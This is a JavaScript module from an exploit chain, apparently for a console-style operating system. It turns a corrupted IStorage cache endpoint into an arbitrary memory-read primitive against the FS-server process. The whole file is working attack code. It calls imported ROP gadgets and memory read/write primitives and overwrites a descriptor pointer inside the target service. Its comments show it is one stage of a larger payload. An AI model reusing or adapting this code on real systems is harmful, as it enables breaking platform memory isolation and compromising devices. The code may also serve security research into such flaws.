// Read FS-server memory through the retained two-bucket cache endpoint.
// The only write this helper issues moves the endpoint's data pointer.

import coreRuntime from "../runtime.mjs";

const {
    AnalysisBytes,
    GADGET_MEMSET,
    allocPage,
    call_rop,
    hex32,
    ipcStorageRead,
    ipcStorageWrite,
    read8,
    read64,
    write8
} = coreRuntime;

const MIN_ADDRESS = 0x100000000;
const MAX_ADDRESS = 0x8000000000;
const CHUNK_BYTES = 0x4000;
const MAX_TRANSFER_BYTES = 0x600000;
const ARRAY_LENGTH = 0x5A0;
const DATA_OFFSET = 0x4000;
const DATA_ENTRY_OFFSET = 0x90;
const DESCRIPTOR_BYTES = 0x30;
const OWNER_BYTES = 0x78;
const READ_POISON = 0xA5n;

let liveFsMemory = null;

// Verify the published endpoint against live FS-server state and arm it for reads.
export async function openFsMemory() {
    if (liveFsMemory?.armed) {
        throw new Error("FS-memory endpoint is already open in this payload");
    }

    const snapshot = readSnapshot();
    const fsMemory = {
        candidateHandle: snapshot.candidateHandle,
        storageSize: snapshot.storageSize,
        array: snapshot.endpoint.array,
        owner: snapshot.endpoint.owner,
        arrayLength: snapshot.endpoint.arrayLength,
        dataOffset: snapshot.endpoint.dataOffset,
        dataEntryOffset: snapshot.endpoint.dataEntryOffset,
        scratchOffset: snapshot.endpoint.scratchOffset,
        domainLayout: snapshot.domainLayout,
        pointer: 0,
        readBuffer: allocPage(CHUNK_BYTES),
        armed: false,
        view: null
    };
    fsMemory.view = makePublicView(fsMemory);

    let arrayProven = false;

    try {
        await verifyArray(fsMemory);
        arrayProven = true;
        await verifyDataDescriptor(fsMemory);
        await verifyOwner(fsMemory);
        await setPointer(fsMemory, fsMemory.array, "openFsMemory");
    } catch (error) {
        if (arrayProven) {
            await parkPointer(fsMemory, "openFsMemory restore");
        }

        throw error;
    }

    fsMemory.armed = true;
    liveFsMemory = fsMemory;
    return fsMemory.view;
}

/**
 * Read a bounded byte range from an FS-server address.
 *
 * The caller must know that the range is mapped. A canonical-looking but unmapped address can
 * terminate the target process before JavaScript can catch the failure. If a read fails after
 * moving the window, call `releaseFsMemory()` from a `finally` block.
 */
export async function readFsMemory(address, length) {
    const fsMemory = armedFsMemory("readFsMemory");

    if (!isMemoryRange(address, length)) {
        throw new Error("invalid FS-memory read range " + hexLoose(address) + "+" + length);
    }

    const result = [];

    for (let at = 0; at < length; at += CHUNK_BYTES) {
        await setPointer(fsMemory, address + at, "readFsMemory");
        const bytes = await storageRead(fsMemory, fsMemory.dataOffset,
                                        Math.min(CHUNK_BYTES, length - at), "readFsMemory");

        for (let index = 0; index < bytes.length; index++) {
            result.push(bytes[index]);
        }
    }

    return result;
}

// Park the descriptor on the owned array. This does not close the retained storage handle.
export async function releaseFsMemory() {
    const fsMemory = armedFsMemory("releaseFsMemory");
    await setPointer(fsMemory, fsMemory.array, "releaseFsMemory");
    return fsMemory.pointer;
}

function makePublicView(fsMemory) {
    return {
        candidateHandle: fsMemory.candidateHandle,
        storageSize: fsMemory.storageSize,
        array: fsMemory.array,
        owner: fsMemory.owner,
        arrayLength: fsMemory.arrayLength,
        dataOffset: fsMemory.dataOffset,
        dataEntryOffset: fsMemory.dataEntryOffset,
        scratchOffset: fsMemory.scratchOffset,
        domainLayout: fsMemory.domainLayout,
        get pointer() {
            return fsMemory.pointer;
        },
        get armed() {
            return fsMemory.armed;
        }
    };
}

function readSnapshot() {
    const snapshot = globalThis.fsMemory;

    if (!snapshot || typeof snapshot !== "object") {
        throw new Error("globalThis.fsMemory is missing; run the main payload first");
    }

    if (!Number.isSafeInteger(snapshot.candidateHandle) || snapshot.candidateHandle <= 0 ||
        !Number.isSafeInteger(snapshot.storageSize) ||
        snapshot.storageSize <= DATA_OFFSET + CHUNK_BYTES) {
        throw new Error("fsMemory snapshot has an invalid retained storage handle or size");
    }

    const endpoint = snapshot.endpoint;

    if (!isValidEndpoint(endpoint)) {
        throw new Error("fsMemory snapshot does not match the retained two-bucket layout");
    }

    if (!isValidDomainLayout(snapshot.domainLayout)) {
        throw new Error("fsMemory snapshot has no valid domain layout anchors");
    }

    return snapshot;
}

function isValidEndpoint(endpoint) {
    return !!endpoint && typeof endpoint === "object" &&
        endpoint.arrayLength === ARRAY_LENGTH &&
        endpoint.dataOffset === DATA_OFFSET &&
        endpoint.dataEntryOffset === DATA_ENTRY_OFFSET &&
        Number.isSafeInteger(endpoint.scratchOffset) &&
        endpoint.scratchOffset >= 0 && endpoint.scratchOffset + 0x10 <= ARRAY_LENGTH &&
        isCanonicalAddress(endpoint.array) && endpoint.array % 8 === 0 &&
        isCanonicalAddress(endpoint.owner) && endpoint.owner % 8 === 0;
}

function isValidDomainLayout(layout) {
    return !!layout && typeof layout === "object" &&
        isCanonicalAddress(layout.rootVptr) && isCanonicalAddress(layout.object) &&
        isCanonicalAddress(layout.domain) && isCanonicalAddress(layout.manager);
}

async function verifyArray(fsMemory) {
    const head = await controlRead(fsMemory, 0, DESCRIPTOR_BYTES, "openFsMemory head");

    if (AnalysisBytes.readU64LE(head, 0) !== 0n ||
        AnalysisBytes.readU64LE(head, 8) !== BigInt(CHUNK_BYTES)) {
        throw new Error("control bucket is not the retained cache array");
    }
}

async function verifyDataDescriptor(fsMemory) {
    const entry = await controlRead(fsMemory, fsMemory.dataEntryOffset,
                                    DESCRIPTOR_BYTES, "openFsMemory data descriptor");
    const pointer = AnalysisBytes.readU64LE(entry, 0x20);

    if (pointer < BigInt(MIN_ADDRESS) || pointer >= BigInt(MAX_ADDRESS)) {
        throw new Error("data descriptor pointer is not canonical: " + hexLoose(pointer));
    }

    const numericPointer = Number(pointer);

    if (!AnalysisBytes.equal(entry, canonicalDataDescriptor(fsMemory, numericPointer))) {
        throw new Error("data descriptor is not canonical: " +
            AnalysisBytes.toHex(entry, 0, DESCRIPTOR_BYTES));
    }

    fsMemory.pointer = numericPointer;
}

async function verifyOwner(fsMemory) {
    await setPointer(fsMemory, fsMemory.owner, "openFsMemory owner");
    const owner = await storageRead(fsMemory, fsMemory.dataOffset, OWNER_BYTES,
                                    "openFsMemory owner");

    if (hasInvalidRetainedOwner(owner, fsMemory)) {
        throw new Error("retained owner no longer has the zero-count layout");
    }
}

function hasInvalidRetainedOwner(owner, fsMemory) {
    return AnalysisBytes.readU64LE(owner, 0x20) !== BigInt(fsMemory.storageSize) ||
        AnalysisBytes.readU64LE(owner, 0x28) !== BigInt(CHUNK_BYTES) ||
        AnalysisBytes.readU64LE(owner, 0x48) !== BigInt(fsMemory.array) ||
        AnalysisBytes.readU64LE(owner, 0x50) !== BigInt(ARRAY_LENGTH) ||
        AnalysisBytes.readU32LE(owner, 0x58) !== 0 ||
        AnalysisBytes.readU64LE(owner, 0x60) !== 14n;
}

async function setPointer(fsMemory, address, stage) {
    if (!isCanonicalAddress(address)) {
        throw new Error(stage + " pointer target is not canonical: " + hexLoose(address));
    }

    const entry = await controlRead(fsMemory, fsMemory.dataEntryOffset,
                                    DESCRIPTOR_BYTES, stage + " descriptor");

    if (!AnalysisBytes.equal(entry,
                             canonicalDataDescriptor(fsMemory, fsMemory.pointer))) {
        throw new Error(stage + " data descriptor changed under us");
    }

    if (address === fsMemory.pointer) {
        return;
    }

    const pointerBytes = new Array(8);
    AnalysisBytes.writeU64LE(pointerBytes, 0, BigInt(address));
    await storageWrite(fsMemory, fsMemory.dataEntryOffset + 0x20, pointerBytes,
                       stage + " pointer");
    fsMemory.pointer = address;
}

async function storageRead(fsMemory, offset, length, stage) {
    if (offset < 0 || length <= 0 || length > CHUNK_BYTES ||
        offset + length > fsMemory.storageSize) {
        throw new Error(stage + " is outside the retained IStorage");
    }

    call_rop(GADGET_MEMSET, fsMemory.readBuffer, READ_POISON, BigInt(length));
    const reply = ipcStorageRead(fsMemory.candidateHandle, offset, length,
                                 fsMemory.readBuffer);

    if (reply.error !== 0 || reply.transport !== 0) {
        throw new Error(stage + " failed transport=" + hex32(reply.transport || 0) +
            " result=" + hex32(reply.error));
    }

    const bytes = new Array(length);
    const wordEnd = length - length % 8;

    for (let index = 0; index < wordEnd; index += 8) {
        let word = read64(fsMemory.readBuffer + BigInt(index));

        for (let byteOffset = 0; byteOffset < 8; byteOffset++) {
            bytes[index + byteOffset] = Number(word & 0xFFn);
            word >>= 8n;
        }
    }

    for (let index = wordEnd; index < length; index++) {
        bytes[index] = Number(read8(fsMemory.readBuffer + BigInt(index)));
    }

    return bytes;
}

async function storageWrite(fsMemory, offset, bytes, stage) {
    if (offset < 0 || bytes.length <= 0 || bytes.length > 8 ||
        offset + bytes.length > fsMemory.storageSize) {
        throw new Error(stage + " is outside the retained descriptor");
    }

    for (let index = 0; index < bytes.length; index++) {
        write8(fsMemory.readBuffer + BigInt(index), BigInt(bytes[index]));
    }

    const reply = ipcStorageWrite(fsMemory.candidateHandle, BigInt(offset),
                                  fsMemory.readBuffer, bytes.length);

    if (reply.error !== 0 || reply.transport !== 0) {
        throw new Error(stage + " failed transport=" + hex32(reply.transport || 0) +
            " result=" + hex32(reply.error));
    }

    const observed = await controlRead(fsMemory, offset, bytes.length,
                                       stage + " readback");

    if (!AnalysisBytes.equal(observed, bytes)) {
        throw new Error(stage + " readback differs");
    }
}

async function controlRead(fsMemory, offset, length, stage) {
    if (offset < 0 || offset + length > fsMemory.arrayLength) {
        throw new Error(stage + " is outside the owned cache array");
    }

    return storageRead(fsMemory, offset, length, stage);
}

async function parkPointer(fsMemory, stage) {
    if (fsMemory.pointer === fsMemory.array) {
        return;
    }

    try {
        await setPointer(fsMemory, fsMemory.array, stage);
    } catch {
        // The original failure is more useful; the next payload revalidates the live descriptor.
    }
}

function armedFsMemory(stage) {
    if (liveFsMemory?.armed) {
        return liveFsMemory;
    }

    throw new Error(stage + " requires an armed endpoint; call openFsMemory() first");
}

function isCanonicalAddress(address) {
    return Number.isSafeInteger(address) && address >= MIN_ADDRESS && address < MAX_ADDRESS;
}

function isMemoryRange(address, length) {
    return Number.isSafeInteger(address) && Number.isInteger(length) &&
        length > 0 && length <= MAX_TRANSFER_BYTES &&
        address >= MIN_ADDRESS && address + length < MAX_ADDRESS;
}

function canonicalDataDescriptor(fsMemory, pointer) {
    const bytes = new Array(DESCRIPTOR_BYTES).fill(0);
    AnalysisBytes.writeU64LE(bytes, 0, BigInt(fsMemory.dataOffset));
    AnalysisBytes.writeU64LE(bytes, 8, BigInt(CHUNK_BYTES));
    bytes[0x10] = 1;
    bytes[0x11] = 1;
    bytes[0x12] = 1;
    AnalysisBytes.writeU64LE(bytes, 0x20, BigInt(pointer));
    AnalysisBytes.writeU64LE(bytes, 0x28, BigInt(CHUNK_BYTES));
    return bytes;
}

function hexLoose(value) {
    if (typeof value === "bigint") {
        return "0x" + value.toString(16);
    }

    if (Number.isInteger(value)) {
        return "0x" + value.toString(16);
    }

    return String(value);
}
